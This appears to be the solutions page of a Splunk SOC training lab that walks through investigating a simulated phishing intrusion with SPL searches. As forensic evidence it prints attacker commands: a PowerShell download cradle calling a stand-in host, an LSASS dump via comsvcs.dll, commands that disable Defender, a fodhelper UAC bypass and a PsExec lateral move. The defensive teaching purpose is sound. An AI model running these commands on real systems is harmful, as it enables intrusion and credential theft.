# Solutions · 03 Splunk SPL: from one alert to the full incident

Time picker: **All time**. Times below are UTC on the scenario day.

## 1. Know your tool
**a) Props precedence.** Splunk applies `props.conf` settings by stanza type, and `source::` stanzas
beat `sourcetype` stanzas. Splunk's own `system/default/props.conf` contains:
```
[source::WinEventLog...]
KV_MODE=none
REPORT-MESSAGE = wel-message, wel-eq-kv, wel-col-kv
```
That stanza matches every source starting with `WinEventLog` - including the lab's
`WinEventLog:Security` and `WinEventLog:Microsoft-Windows-Sysmon/Operational`. `KV_MODE=none` there
wins over `KV_MODE=json` in `[sysmon:json]`, so no JSON field would be extracted and
`EventID=4720` would match nothing. The lab app overrides the same `source::` stanza with
`KV_MODE = json` (app settings beat `system/default`).
```spl
| rest splunk_server=local /servicesNS/nobody/soclab/configs/conf-props
| search title="source::WinEventLog..." OR title="sysmon:json"
| table title eai:acl.app KV_MODE
```
<!-- expect: source::WinEventLog...; json; soclab -->

When fields "disappear" in Splunk, check precedence with `splunk btool props list <stanza> --debug`
(this is how the lab's bug was found while building it).

**b) OR binds tighter than AND.**
```spl
index=sysmon EventID=3 OR EventID=22 Computer="SRV-FILE-01*" | stats count by Computer EventID
```
<!-- expect: SRV-FILE-01.meridian.local; 636 -->

Only SRV-FILE-01 rows come back. Splunk evaluates it as `EventID=3 OR EventID=22` first, then ANDs the
host filter. In most programming languages AND binds tighter and you would get every EventID 3 from every
host. In SPL, `OR` is evaluated before the implicit `AND`. Use parentheses whenever you mix them.

## 2. Is the alert real?
```spl
`sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
| table _time Computer User CommandLine
```
<!-- expect: j.harlow; WS-FIN-07.meridian.local; -enc -->

09:31:40, WS-FIN-07, MERIDIAN\j.harlow:
`cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA...`. Decoded (UTF-16LE base64, see module 02):
`IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')`.

**True positive.** A spreadsheet started a hidden PowerShell that downloads a script from the internet
and runs it in memory. No business workflow at Meridian does that.

## 3. First two minutes
```spl
`sysmon` Computer="WS-FIN-07*" (EventID=1 OR EventID=11 OR EventID=13 OR EventID=22)
| eval tod=strftime(_time, "%H:%M:%S")
| where tod>="09:31:00" AND tod<="09:32:10"
| eval what=coalesce(CommandLine, TargetFilename, TargetObject, QueryName)
| table tod EventID Image what
| sort tod
```
<!-- expect: Q4_Payroll_Adjustment.xlsm; files.dropzone-share.test; TeamsUpdater; schtasks.exe; msteamsupd.exe -->

| tod | ID | What it means |
|---|---|---|
| 09:31:18 | 11 | OUTLOOK.EXE saves `Q4_Payroll_Adjustment.xlsm` to its attachment cache - the user opened an attachment |
| 09:31:22 | 1 | EXCEL.EXE opens that file |
| 09:31:40 | 1 | Excel (macro) starts `cmd.exe /c powershell ... -enc` |
| 09:31:40 | 1 | cmd starts hidden, encoded PowerShell |
| 09:31:43 | 22 | PowerShell resolves `files.dropzone-share.test` |
| 09:31:47 | 11 | PowerShell writes `...\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe` |
| 09:31:52 | 13 | PowerShell adds Run value `TeamsUpdater` |
| 09:31:55 | 1 | schtasks.exe creates task `\Microsoft\Windows\OneDriveSync Health` |
| 09:32:03 | 1 | PowerShell starts `msteamsupd.exe` |
| 09:32:05 | 22 | msteamsupd.exe resolves `sync.cloudmetrics-api.test` (C2) |

## 4. Where did the document come from?
```spl
`sysmon` EventID=11 TargetFilename="*Content.Outlook*" | table _time Computer Image TargetFilename
```
<!-- expect: OUTLOOK.EXE; Q4_Payroll_Adjustment.xlsm -->

```spl
`email` "AttachmentNames{}"="*.xlsm"
| rename "AttachmentNames{}" AS attachment "AttachmentSHA256{}" AS sha256
| stats count values(RecipientAddress) AS recipients values(Status) AS status by SenderAddress FromIP Subject attachment sha256
```
<!-- expect: payroll-notice@meridian-freight-hr.test; 198.51.100.140; f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0; l.moreau -->

```spl
`email` SenderAddress="payroll-notice@meridian-freight-hr.test" | stats count by Status DeliveryLocation
```
<!-- expect: Delivered; FilteredAsSpam; Junk folder -->

- Sender `payroll-notice@meridian-freight-hr.test` (a look-alike domain: `meridian-freight-hr`, not
  `meridianfreight.com`), from 198.51.100.140, at 09:12:07.
- Subject "ACTION REQUIRED: Q4 Payroll Adjustment - review before Friday", attachment
  `Q4_Payroll_Adjustment.xlsm`, SHA256 `f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0`.
- 5 finance recipients: j.harlow, p.nakamura, d.whitfield, s.ibrahim (**4 Inbox**) and l.moreau (Junk).

The other three inbox recipients are still at risk until the email is purged - scoping is not finished
when you find patient zero.

## 5. The payload
```spl
`sysmon` EventID=22 | `ti_match(QueryName)` | where isnotnull(ti_threat)
| stats count min(_time) AS first by Computer Image QueryName ti_threat
| eval first=strftime(first, "%H:%M:%S")
```
<!-- expect: files.dropzone-share.test; QuillBeacon stager; sync.cloudmetrics-api.test; QuillBeacon C2 -->

```spl
`sysmon` EventID=1 Image="*\\msteamsupd.exe" | stats values(sha256) AS sha256 values(IntegrityLevel) AS integrity by Computer Image
```
<!-- expect: 88A8CCCF1402DE2ACCC7FF68C028B073E5D2357421D20F83A95CE9C17A372987 -->

```spl
| inputlookup soclab_threat_intel | search type=sha256 | table indicator threat confidence source
```
<!-- expect: 88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987; QuillBeacon implant -->

`files.dropzone-share.test` (203.0.113.80) served `a.ps1`, which downloaded `msteamsupd.exe` to
`C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\`. SHA256
`88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987` = **QuillBeacon implant**
(PartnerCERT, confidence 95). Sysmon prints hashes in upper case and the lookup is case-insensitive.

## 6. Persistence
```spl
`sysmon` EventID=13 Details="*msteamsupd.exe" | table _time Image TargetObject Details
```
<!-- expect: TeamsUpdater -->

```spl
`winsec` EventID=4698 | table _time Computer SubjectUserName TaskName
```
<!-- expect: OneDriveSync Health; j.harlow -->

1. **Run key** `HKU\S-1-5-21-...-1104\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\TeamsUpdater` -> the
   implant (T1547.001).
2. **Scheduled task** `\Microsoft\Windows\OneDriveSync Health`, trigger *on logon* (schtasks at 09:31:55,
   confirmed by Security 4698 at 09:31:56) (T1053.005). Names that imitate Microsoft products are a classic
   way to hide.

## 7. C2
```spl
`sysmon` EventID=3 Image="*\\msteamsupd.exe"
| stats count min(_time) AS first max(_time) AS last by DestinationIp DestinationHostname DestinationPort
| eval first=strftime(first, "%H:%M:%S"), last=strftime(last, "%H:%M:%S")
```
<!-- expect: 203.0.113.66; sync.cloudmetrics-api.test; 867 -->

```spl
`sysmon` EventID=3 Image="*\\msteamsupd.exe" DestinationIp="203.0.113.66"
| sort 0 _time
| streamstats current=f last(_time) AS prev
| eval delta=_time-prev
| stats count avg(delta) AS avg_s stdev(delta) AS stdev_s min(delta) AS min_s max(delta) AS max_s
```
<!-- expect: 867 -->

`msteamsupd.exe` -> `sync.cloudmetrics-api.test` / 203.0.113.66 on port 80, 867 connections from 09:32:05
until 23:58. Average interval **~60 s**, standard deviation **~4 s**: a 60-second beacon with about **±10 %
jitter** (min ~54 s, max ~66 s, ignoring the one short gap after the large upload). Malware adds jitter to
avoid perfectly regular timing; the low standard deviation still gives it away.
(`sort 0` sorts all events; plain `sort` stops at 10,000.)

## 8. Hands on keyboard
```spl
`sysmon` EventID=1 ParentImage="*\\msteamsupd.exe" | sort _time | table _time Image CommandLine IntegrityLevel
```
<!-- expect: whoami; Domain Admins; nltest; ipconfig; net  view; fodhelper.exe; Set-MpPreference; MiniDump; pe.exe -->

| Time | Command | ATT&CK |
|---|---|---|
| 10:02:10 | `whoami /all` | T1033 System Owner/User Discovery |
| 10:02:27 | `net group "Domain Admins" /domain` | T1069.002 Domain Groups |
| 10:02:56 | `nltest /dclist:meridian.local` | T1482 Domain Trust Discovery |
| 10:03:25 | `ipconfig /all` | T1016 System Network Configuration Discovery |
| 10:03:42 | `net view \\SRV-FILE-01` | T1135 Network Share Discovery |
| 10:10:21 | `fodhelper.exe` | T1548.002 Bypass UAC |
| 10:11:40 | `Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\Users\Public` | T1685 Disable or Modify Tools |
| 10:15:03 | `rundll32 comsvcs.dll, MiniDump 724 ...` | T1003.001 LSASS Memory |
| 10:20:02 | `del C:\Users\Public\lsass.dmp` | T1070.004 File Deletion |
| 10:38:12 | `pe.exe \\SRV-FILE-01 ... -s cmd.exe` | T1021.002 / T1569.002 |

Note (ATT&CK v18+): "Defense Evasion" was split into **Stealth** and **Defense Impairment**; disabling
Defender is now T1685 and clearing event logs T1685.005.

## 9. Getting SYSTEM-level power (UAC bypass)
```spl
`sysmon` (EventID=12 OR EventID=13) TargetObject="*ms-settings*" | sort _time | table _time EventID EventType Image TargetObject Details
```
<!-- expect: DelegateExecute; DeleteKey; ms-settings -->

```spl
`sysmon` EventID=1 (Image="*\\fodhelper.exe" OR ParentImage="*\\fodhelper.exe") | table _time ParentImage Image IntegrityLevel
```
<!-- expect: High; fodhelper.exe -->

At 10:10:20 the implant set `HKCU\Software\Classes\ms-settings\Shell\Open\command` (Default) to its own
path plus an empty `DelegateExecute`, then ran `fodhelper.exe`. fodhelper auto-elevates and reads that key,
so it launched a **second copy of msteamsupd.exe with High integrity** (10:10:22). At 10:10:24 the key was
deleted (Sysmon 12) to hide it. Technique: **T1548.002 Bypass User Account Control**. (j.harlow was a local
admin on her own workstation - that is what made the bypass possible.)

## 10. Credentials
```spl
`sysmon` (EventID=10 OR (EventID=11 TargetFilename="*lsass.dmp") OR (EventID=1 CommandLine="*MiniDump*"))
| sort _time | table _time EventID Image SourceImage TargetImage GrantedAccess TargetFilename CommandLine
```
<!-- expect: lsass.exe; 0x1FFFFF; lsass.dmp; comsvcs.dll -->

```spl
index=wineventlog source="*Windows Defender*" | table _time Computer EventID
```
<!-- expect: 5001; 5007 -->

```spl
`zeek(conn)` | where 'id.resp_h'="203.0.113.66" | sort - orig_bytes | head 1 | table _time id.orig_h id.resp_h orig_bytes duration
```
<!-- expect: 3200200; 10.10.20.57 -->

- 10:11:40-41: real-time protection turned off and `C:\Users\Public` excluded (Defender events 5001, 5007).
- 10:15:03: `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full`
  - a built-in Windows DLL used to dump **LSASS (PID 724)**. Sysmon 10 shows rundll32 opening lsass.exe with
  `GrantedAccess 0x1FFFFF` (full access); Sysmon 11 shows `C:\Users\Public\lsass.dmp` written (T1003.001).
- 10:16:31: a **3.2 MB** POST to the C2 (`/api/v2/upload`) - the dump leaving the network (T1041).
- 10:20:02: the dump file deleted.

LSASS contained the credentials of everyone logged on since boot - including m.reyes, the domain admin who
RDP'd in at 08:47 (module 02, task 8).

## 11. Lateral movement
```spl
`sysmon` EventID=1 OriginalFileName="psexec.c" | table _time Computer Image CommandLine
```
<!-- expect: pe.exe; Summer2026!; PsExec.exe -->

```spl
`winsec` (EventID=4648) OR (EventID=4624 LogonType=3 AuthenticationPackageName=NTLM Computer="SRV-FILE-01*") OR (EventID=5140 ShareName="*ADMIN$")
| table _time Computer EventID SubjectUserName TargetUserName IpAddress TargetServerName ShareName
```
<!-- expect: 4648; m.reyes; SRV-FILE-01; ADMIN$ -->

```spl
`winsys` EventID=7045 | table _time Computer ServiceName ImagePath AccountName
```
<!-- expect: PSEXESVC; SRV-FILE-01.meridian.local; WS-SALES-11.meridian.local -->

At 10:38:12 the elevated implant ran `C:\Users\Public\pe.exe \\SRV-FILE-01 -accepteula -u MERIDIAN\m.reyes
-p Summer2026! -s cmd.exe`. Evidence:
1. Sysmon 1: `pe.exe` has `OriginalFileName = psexec.c` - **PsExec renamed** (T1036.003); it was dropped by
   the implant at 10:36:50 (Sysmon 11, T1570).
2. Security 4648 on WS-FIN-07: j.harlow's session used **m.reyes'** explicit credentials for SRV-FILE-01.
3. Security 4624 on SRV-FILE-01: network logon (type 3, NTLM, elevated) for m.reyes from 10.10.20.57,
   plus 5140 access to `\\*\ADMIN$`.
4. System 7045 on SRV-FILE-01: service **PSEXESVC** installed; Sysmon shows PSEXESVC.exe starting cmd.exe as SYSTEM.

The worst part: the domain admin's **password in clear text** in the command line (it is now in every log
that collected it - reset it immediately). Note that 7045 PSEXESVC also appears on WS-SALES-11 at 15:20:
that is m.reyes' own, legitimate PsExec from WS-IT-01 (real `PsExec.exe` path) - the same event can be
benign or malicious; context decides.

## 12. The file server, and the timeline
```spl
`sysmon` EventID=1 Computer="SRV-FILE-01*" User="NT AUTHORITY\\SYSTEM" (ParentImage="*\\cmd.exe" OR ParentImage="*\\PSEXESVC.exe")
| sort _time | table _time ParentImage Image CommandLine
```
<!-- expect: svc_bkp; Domain Admins; rar.exe; dnsx.ps1; wevtutil -->

```spl
`winsec` EventID IN (4720, 4728, 1102) | table _time Computer EventID SubjectUserName TargetUserName MemberName
```
<!-- expect: DC01.meridian.local; svc_bkp; Domain Admins; 1102 -->

```spl
`sysmon` EventID=22 Computer="SRV-FILE-01*" QueryName="*.t.exfil-dns.test"
| stats count dc(QueryName) AS unique min(_time) AS first max(_time) AS last by Image
| eval first=strftime(first, "%H:%M:%S"), last=strftime(last, "%H:%M:%S")
```
<!-- expect: 636; powershell.exe -->

Why you can still see SRV-FILE-01's events after `wevtutil cl Security` (11:55:40, event 1102): they were
forwarded to the SIEM as they happened. Clearing a local log only removes the local copy - which is exactly
why central log collection matters. The 1102 event itself is a high-fidelity alert.

One search for the whole timeline:
```spl
(`sysmon` EventID=1 (ParentImage="*\\EXCEL.EXE" OR ParentImage="*\\msteamsupd.exe" OR ParentImage="*\\fodhelper.exe" OR ParentImage="*\\PSEXESVC.exe" OR (Computer="SRV-FILE-01*" ParentImage="*\\cmd.exe")))
 OR (`sysmon` EventID=10)
 OR (`winsec` EventID IN (4648, 4720, 4728, 1102))
 OR (`winsec` EventID=4624 LogonType=10)
 OR (`winsys` EventID=7045 Computer="SRV-FILE-01*")
| eval what=coalesce(CommandLine, TargetImage, ServiceName, TargetUserName)
| sort _time
| table _time Computer EventID Image what
```
<!-- expect: m.reyes; cmd.exe; svc_bkp; PSEXESVC; wevtutil -->

| Time (UTC) | Host | What happened | ATT&CK |
|---|---|---|---|
| 08:47:05 | WS-FIN-07 | m.reyes (domain admin) RDPs in from WS-IT-01 | (precondition) |
| 09:12:07 | email | Phish with `Q4_Payroll_Adjustment.xlsm` to 5 finance users | T1566.001 |
| 09:31:22 | WS-FIN-07 | j.harlow opens the attachment in Excel | T1204.002 |
| 09:31:40 | WS-FIN-07 | Macro -> cmd -> hidden encoded PowerShell | T1059.001, T1059.003 |
| 09:31:47 | WS-FIN-07 | Implant `msteamsupd.exe` downloaded and written | T1105 |
| 09:31:52 | WS-FIN-07 | Run key `TeamsUpdater` + scheduled task | T1547.001, T1053.005 |
| 09:32:05 | WS-FIN-07 | C2 beacon every ~60 s to sync.cloudmetrics-api.test | T1071.001 |
| 10:02:10 | WS-FIN-07 | Discovery (whoami, net group, nltest, ipconfig, net view) | T1033, T1069.002, T1482, T1016, T1135 |
| 10:10:20 | WS-FIN-07 | fodhelper UAC bypass -> High integrity | T1548.002 |
| 10:11:40 | WS-FIN-07 | Defender real-time protection disabled | T1685 |
| 10:15:03 | WS-FIN-07 | LSASS dumped with comsvcs.dll | T1003.001 |
| 10:16:31 | WS-FIN-07 | 3.2 MB dump uploaded to C2 | T1041 |
| 10:38:12 | WS-FIN-07 -> SRV-FILE-01 | Renamed PsExec with m.reyes' password | T1021.002, T1569.002, T1036.003 |
| 10:52:31 | DC01 | `svc_bkp` created and added to Domain Admins | T1136.002, T1098 |
| 11:05:10 | SRV-FILE-01 | Finance share archived with a password (`rar -hp`) | T1560.001 |
| 11:20-11:48 | SRV-FILE-01 | 636 DNS TXT queries to t.exfil-dns.test via 203.0.113.53 | T1048.003 |
| 11:55:40 | SRV-FILE-01 | Security log cleared | T1685.005 |
| 13:15:02 | DC01 | `svc_bkp` used from WS-FIN-07 (NTLM, 4624) | T1078.002 |

Every row is backed by a search above (the last one: `` `winsec` EventID=4624 TargetUserName=svc_bkp ``).
